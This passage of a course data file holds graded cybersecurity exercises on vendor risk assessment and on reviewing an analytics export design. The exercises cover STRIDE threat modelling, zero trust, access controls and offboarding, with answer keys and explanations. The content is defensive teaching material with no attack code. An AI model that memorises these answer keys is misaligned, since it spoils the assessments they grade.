          { id: "c", label: "Accept it, because big vendors are automatically secure" },
          { id: "d", label: "Skip the assessment, because the contract will cover any breach" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a breach at the vendor is a breach of your data, and the organisation that controls the data usually stays accountable. Assuming a big name is secure is a mistake the lesson names.",
      },
      {
        id: "three-questions",
        kind: "table",
        lesson: 1,
        prompt: "For the tiering of Brightwell, match each question to what it measures.",
        columns: ["Question", "What it tells you"],
        rows: [
          { id: "q-data", label: "What data do they hold?", cells: [{ id: "q-data", column: "What it tells you" }] },
          { id: "q-reach", label: "What can they reach?", cells: [{ id: "q-reach", column: "What it tells you" }] },
          { id: "q-down", label: "What happens to us if they are down for a week?", cells: [{ id: "q-down", column: "What it tells you" }] },
        ],
        options: [
          { id: "sensitivity", label: "How sensitive the data is" },
          { id: "access", label: "How much access an attacker could gain through them" },
          { id: "criticality", label: "How critical the service is" },
          { id: "price", label: "Whether the price is fair" },
        ],
        answer: { "q-data": "sensitivity", "q-reach": "access", "q-down": "criticality" },
        explanation:
          "Lesson 1: group vendors by the data they hold, the access they have and how critical the service is. Higher tiers get deeper assessment, and bank details and national identifiers put payroll high.",
      },
      {
        id: "claims",
        kind: "multi",
        lesson: 2,
        prompt: "Which of Brightwell's questionnaire answers are claims you still need evidence for? Choose all that apply.",
        options: [
          { id: "soc", label: "A SOC 2 Type II report is available" },
          { id: "enc", label: "Data is encrypted in transit and at rest" },
          { id: "mfa", label: "MFA is enforced for staff" },
          { id: "all", label: "None: a yes answer is enough" },
        ],
        answer: ["soc", "enc", "mfa"],
        explanation:
          "Lesson 2: answers alone are only claims. Ask for the report, and for evidence that the encryption and MFA exist, such as policies, an architecture description or test results. Accepting yes answers without evidence is a named mistake.",
      },
      {
        id: "report",
        kind: "multi",
        lesson: 2,
        prompt: "What is wrong with the SOC 2 report for this purchase? Choose all that apply.",
        options: [
          { id: "scope", label: "It covers Brightwell Payroll Classic, not the Cloud product we would use" },
          { id: "period", label: "The period ended two months ago and began 14 months ago, so the newest product launched after it" },
          { id: "exceptions", label: "It lists exceptions about access reviews that need follow-up" },
          { id: "type", label: "Type II reports are weaker than Type I" },
          { id: "unqualified", label: "An unqualified opinion means no one needs to read it" },
        ],
        answer: ["scope", "period", "exceptions"],
        explanation:
          "Lesson 2: read the report, do not just file it. Check that the right service is in scope, how recent the period is and what exceptions the auditor noted. Type II is the stronger report, not the weaker.",
      },
      {
        id: "decision",
        kind: "single",
        lesson: 2,
        prompt: "What decision fits the evidence so far?",
        options: [
          { id: "a", label: "Approve with conditions, or hold the decision: ask for evidence covering the Cloud product, MFA for customer users and a plan for the exceptions, and record the reasons" },
          { id: "b", label: "Approve outright, because the answers were all positive" },
          { id: "c", label: "Reject without explanation because no vendor is perfect" },
          { id: "d", label: "Approve and never revisit the conditions" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: score the answers against your requirements, list the gaps and decide to approve, approve with conditions or reject, recording the reasons. Never following up on conditions is a named mistake.",
      },
      {
        id: "clauses",
        kind: "multi",
        lesson: 3,
        prompt: "Which clauses should security ask legal and procurement to put in the contract? Choose all that apply.",
        options: [
          { id: "dpa", label: "A data processing agreement setting what Brightwell may do with the staff data" },
          { id: "breach", label: "Breach notification within a stated time shorter than our own 72 hours" },
          { id: "sub", label: "Notice of, and approval for, new subprocessors, with the same obligations passed down" },
          { id: "exit", label: "Data return, secure deletion with written confirmation, and removal of access on termination" },
          { id: "vague", label: "A promise of 'industry-standard security' with no measurable requirement" },
          { id: "undue", label: "Notification 'without undue delay' with no deadline" },
        ],
        answer: ["dpa", "breach", "sub", "exit"],
        explanation:
          "Lesson 3: the contract turns requirements into obligations. Vague wording and a breach clause with no deadline are named mistakes, and the vendor's clock must be shorter than your own 72 hours.",
      },
      {
        id: "access",
        kind: "table",
        lesson: 4,
        prompt: "Decide what to do with each part of Brightwell's draft access request.",
        columns: ["Request", "Response"],
        rows: [
          { id: "a-account", label: "One shared login, 'brightwell-support'", cells: [{ id: "a-account", column: "Response" }] },
          { id: "a-vpn", label: "Standing VPN into the office network", cells: [{ id: "a-vpn", column: "Response" }] },
          { id: "a-rights", label: "Administrator on the HR system, until further notice", cells: [{ id: "a-rights", column: "Response" }] },
        ],
        options: [
          { id: "named", label: "Refuse; issue named individual accounts with MFA, federated through our identity provider" },
          { id: "broker", label: "Refuse; give access through a logged jump host or remote support tool limited to the HR system" },
          { id: "jit", label: "Refuse; give only the rights needed, enabled for the support window and then switched off" },
          { id: "accept", label: "Accept as requested" },
        ],
        answer: { "a-account": "named", "a-vpn": "broker", "a-rights": "jit" },
        explanation:
          "Lesson 4: give each person a named account with MFA, broker access through a jump host that limits and logs sessions instead of a standing VPN, and make elevated access time limited. A shared account and permanent access are named mistakes.",
      },
      {
        id: "watch",
        kind: "multi",
        lesson: 4,
        prompt: "How should the vendor's activity be watched? Choose all that apply.",
        options: [
          { id: "siem", label: "Send vendor logins and admin actions to the SIEM" },
          { id: "alerts", label: "Alert on logins at unusual hours, from new locations or to systems outside their scope" },
          { id: "oauth", label: "Review any permissions granted to connected apps, and keep the narrowest scope" },
          { id: "none", label: "Do not log it, because the contract already covers incidents" },
        ],
        answer: ["siem", "alerts", "oauth"],
        explanation:
          "Lesson 4: log and watch vendor activity, and review the permissions you grant. A clause is a remedy, not a defence, and without logs an incident cannot be investigated.",
      },
      {
        id: "offboard",
        kind: "order",
        lesson: 5,
        prompt: "Years later Brightwell is replaced. Put the offboarding steps in a sensible order.",
        items: [
          { id: "inventory", label: "Update the vendor inventory, close the risk entries and record lessons learned" },
          { id: "delete", label: "Require secure deletion by the vendor, with written confirmation including backups" },
          { id: "accounts", label: "Disable every vendor account, federation link and SSO registration, and revoke keys, tokens and consents" },
          { id: "export", label: "Export our data in a usable form" },
        ],
        answer: ["accounts", "export", "delete", "inventory"],
        explanation:
          "Lesson 5: remove access and rotate secrets, export your data, then require deletion with written confirmation, and finally update the inventory. Switching off the invoice but leaving accounts active is a named mistake.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "security-architecture-and-zero-trust-design",
    slug: "review-an-architecture-design",
    ticket: {
      id: "REQ-4085",
      title: "Review an Architecture Design",
      priority: "Normal",
      from: "Tomas Reyes, Product Lead",
      request:
        "We want to launch a customer analytics export feature in the Brightfield portal. Review the design, threat-model it, tell us which controls are required and whether it can be approved.",
      requirements: [
        "Use the evidence on this page: the design document, the data flows, the access plan and the remote-work notes.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "design",
        title: "Design document (draft)",
        kind: "note",
        body:
          "Feature: Analytics export for Brightfield Ltd customers\nPurpose: customers request a CSV of their own usage data and download it.\nComponents: web browser, API process, export worker, customer database, storage bucket for finished files, email provider for the download link.\nData: customer usage records (confidential).\nNot stated: how staff sign in to the admin console, where logs are sent and how long they are kept.\nNot stated: what happens if the policy service that checks access is unreachable.",
      },
      {
        id: "flows",
        title: "Data flows",
        kind: "table",
        body:
          "Flow | From | To | Crosses a trust boundary?\nF1 | Customer browser | API process | Yes (internet)\nF2 | API process | Customer database | No (same private segment)\nF3 | Export worker | Storage bucket | Yes (storage service)\nF4 | Email provider | Customer inbox | Yes (third party)",
      },
      {
        id: "access",
        title: "Access plan",
        kind: "table",
        body:
          "Item | Current plan\nCustomer sign-in | Built in-house, password only\nStaff admin console | Shared admin account, password in the team wiki\nFinished export files | Storage bucket link, never expires\nContractor laptops | Unmanaged, full VPN into the office network\nWorker credentials | API key stored in the code repository",
      },
    ],
    parts: [
      {
        id: "missing",
        kind: "multi",
        lesson: 1,
        prompt: "The design document leaves things out. Which open items must the review send back? Choose all that apply.",
        options: [
          { id: "staffauth", label: "How staff users prove who they are" },
          { id: "logs", label: "Where logs go and how long they are kept" },
          { id: "failure", label: "What happens when a component such as the policy service fails" },
          { id: "colour", label: "The colour scheme of the export page" },
          { id: "logo", label: "Whether the document has the company logo" },
        ],
        answer: ["staffauth", "logs", "failure"],
        explanation:
          "Lesson 1: reviewers ask how users and services prove who they are, what is logged and what happens when a component fails. Looking only at the diagram and never asking what is missing from it is the mistake the lesson names.",
      },
      {
        id: "decision",
        kind: "single",
        lesson: 1,
        prompt: "Which outcome and feedback fit the review of this design as written?",
        options: [
          { id: "a", label: "Approve with conditions or send back, with specific, testable requirements for each open item" },
          { id: "b", label: "Approve it and tell Tomas to improve security later" },
          { id: "c", label: "Reject it with the note: improve security" },
          { id: "d", label: "Wait until the feature is built, then review it" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the outcome is approve, approve with conditions or send back, and feedback must be a specific, testable requirement. Vague feedback and reviewing only at the end, when the design is fixed and costly to change, are both named mistakes.",
      },
      {
        id: "zt",
        kind: "multi",
        lesson: 2,
        prompt: "Which statements describe zero trust correctly? Choose all that apply.",
        options: [
          { id: "verify", label: "Every request is verified explicitly, and access is limited to what is needed" },
          { id: "breach", label: "You design as if a breach has already happened" },
          { id: "approach", label: "It is an approach, not a single product you can buy" },
          { id: "vpn", label: "A VPN with MFA is complete zero trust" },
          { id: "login", label: "Checking identity once at login is enough for the whole session" },
        ],
        answer: ["verify", "breach", "approach"],
        explanation:
          "Lesson 2: verify explicitly, use least privilege and assume breach. A VPN with MFA still gives broad network access after login, and checking identity once and never again is a mistake the lesson names.",
      },
      {
        id: "pdp",
        kind: "table",
        lesson: 2,
        prompt: "Match each component of the zero trust logic to its job.",
        columns: ["Component", "Job"],
        rows: [
          { id: "pdp", label: "Policy decision point", cells: [{ id: "pdp", column: "Job" }] },
          { id: "pep", label: "Policy enforcement point", cells: [{ id: "pep", column: "Job" }] },
          { id: "ca", label: "Conditional access rule", cells: [{ id: "ca", column: "Job" }] },
        ],
        options: [
          { id: "decide", label: "Decides whether access is allowed" },
          { id: "apply", label: "Applies the decision by allowing or blocking" },
          { id: "context", label: "Makes access depend on user, device and context" },
          { id: "encrypt", label: "Encrypts the storage bucket" },
        ],
        answer: { pdp: "decide", pep: "apply", ca: "context" },
        explanation:
          "Lesson 2: NIST describes a policy decision point that decides and a policy enforcement point that allows or blocks, fed by user, device and context information; conditional access rules express that context.",
      },
      {
        id: "stride",
        kind: "table",
        lesson: 3,
        prompt: "Pick the STRIDE category for each threat found on flow F1 (browser to API).",
        columns: ["Threat", "STRIDE category"],
        rows: [
          { id: "t1", label: "A stolen session token is used by another person", cells: [{ id: "t1", column: "STRIDE category" }] },
          { id: "t2", label: "A request body is altered in transit", cells: [{ id: "t2", column: "STRIDE category" }] },
          { id: "t3", label: "A user denies having exported customer data", cells: [{ id: "t3", column: "STRIDE category" }] },
          { id: "t4", label: "An error message reveals database details", cells: [{ id: "t4", column: "STRIDE category" }] },
          { id: "t5", label: "A normal user calls an admin endpoint", cells: [{ id: "t5", column: "STRIDE category" }] },
        ],
        options: [
          { id: "s", label: "Spoofing" },
          { id: "t", label: "Tampering" },
          { id: "r", label: "Repudiation" },
          { id: "i", label: "Information disclosure" },
          { id: "d", label: "Denial of service" },
          { id: "e", label: "Elevation of privilege" },
        ],
        answer: { t1: "s", t2: "t", t3: "r", t4: "i", t5: "e" },
        explanation:
          "Lesson 3: STRIDE tests each element for spoofing, tampering, repudiation, information disclosure, denial of service and elevation of privilege, and each maps to a property you want, such as authentication, integrity and authorisation.",
      },
      {
        id: "boundary",
        kind: "multi",
        lesson: 3,
        prompt: "Threats concentrate where data crosses a trust boundary. Which flows must you check first? Choose all that apply.",
        options: [
          { id: "f1", label: "F1: customer browser to API process" },
          { id: "f3", label: "F3: export worker to storage bucket" },
          { id: "f4", label: "F4: email provider to customer inbox" },
          { id: "f2", label: "F2: API process to customer database (no boundary crossed)" },
        ],
        answer: ["f1", "f3", "f4"],
        explanation:
          "Lesson 3: check every arrow that crosses a trust boundary. F2 stays inside one private segment, so it is lower priority, though it is still part of the model.",
      },
      {
        id: "controls",
        kind: "table",
        lesson: 4,
        prompt: "Choose the control that answers each weakness in the access plan.",
        columns: ["Weakness", "Control"],
        rows: [
          { id: "c-login", label: "Customer sign-in built in-house, password only", cells: [{ id: "c-login", column: "Control" }] },
          { id: "c-admin", label: "Shared admin account with its password in the wiki", cells: [{ id: "c-admin", column: "Control" }] },
          { id: "c-link", label: "Export download link that never expires", cells: [{ id: "c-link", column: "Control" }] },
          { id: "c-key", label: "Worker API key stored in the code repository", cells: [{ id: "c-key", column: "Control" }] },
        ],
        options: [
          { id: "idp", label: "Use a managed identity provider with MFA" },
          { id: "named", label: "Named admin accounts through the identity provider, with an offline break-glass account" },
          { id: "expire", label: "Short-lived download links that expire" },
          { id: "vault", label: "A managed identity or short-lived credential, with secrets in a vault" },
          { id: "tool", label: "Buy another monitoring tool" },
        ],
        answer: { "c-login": "idp", "c-admin": "named", "c-link": "expire", "c-key": "vault" },
        explanation:
          "Lessons 4 and 5: link each control to a specific threat. A managed identity provider, a few tested emergency accounts, short-lived access and a vault for secrets are the patterns the lessons give; adding a tool tied to no threat is a named mistake.",
      },
      {
        id: "tradeoff",
        kind: "multi",
        lesson: 4,
        prompt: "The team cannot move the contractors' laptops to managed devices before launch. Which actions fit the lesson on trade-offs? Choose all that apply.",
        options: [
          { id: "comp", label: "Record a compensating control, such as browser-only access for contractors" },
          { id: "exception", label: "Record an exception with a named owner and an expiry date" },
          { id: "adr", label: "Write a short decision record with the options, the choice and the consequences" },
          { id: "silent", label: "Accept the risk without an owner or a review date" },
          { id: "awkward", label: "Pick a control so awkward that contractors will work around it" },
        ],
        answer: ["comp", "exception", "adr"],
        explanation:
          "Lesson 4: where a required control cannot be met, record a compensating control and a time-limited exception with an owner, and keep a decision record. Accepting risk without an owner, or choosing a control users work around, is named as a mistake.",
      },
      {
        id: "remote",
        kind: "single",
        lesson: 5,
        prompt: "Contractors use unmanaged laptops with a full VPN into the office network. What does the remote-work pattern recommend?",
        options: [
          { id: "a", label: "Give access to specific applications through an access proxy or ZTNA service, browser-only for unmanaged devices, and no flat VPN" },
          { id: "b", label: "Keep the full VPN, because it has MFA" },
          { id: "c", label: "Trust the home network because the contractors are known" },
          { id: "d", label: "Remove all logging so contractor traffic is not recorded" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: treat the home network as untrusted and prefer per-application access through ZTNA over a flat VPN. Granting full-network VPN access to unmanaged devices is a mistake the lesson names.",
      },
      {
        id: "failclosed",
        kind: "multi",
        lesson: 5,
        prompt: "Which patterns should the design adopt for the SaaS feature itself? Choose all that apply.",
        options: [
          { id: "tenant", label: "Check the tenant on the server for every query, and test it" },
          { id: "closed", label: "Fail closed: deny access if the policy service is unreachable, with emergency handling decided in advance" },
          { id: "logs", label: "Send audit logs to the SIEM" },
          { id: "ui", label: "Enforce the tenant check only in the user interface" },
          { id: "open", label: "Allow access if the policy service cannot answer, to avoid outages" },
        ],
        answer: ["tenant", "closed", "logs"],
        explanation:
          "Lesson 5: in a multi-tenant system enforce the tenant check on the server, fail closed and send audit logs to your SIEM. A check only in the interface, or failing open, leaves customers and data exposed.",
      },
    ],
  },
];
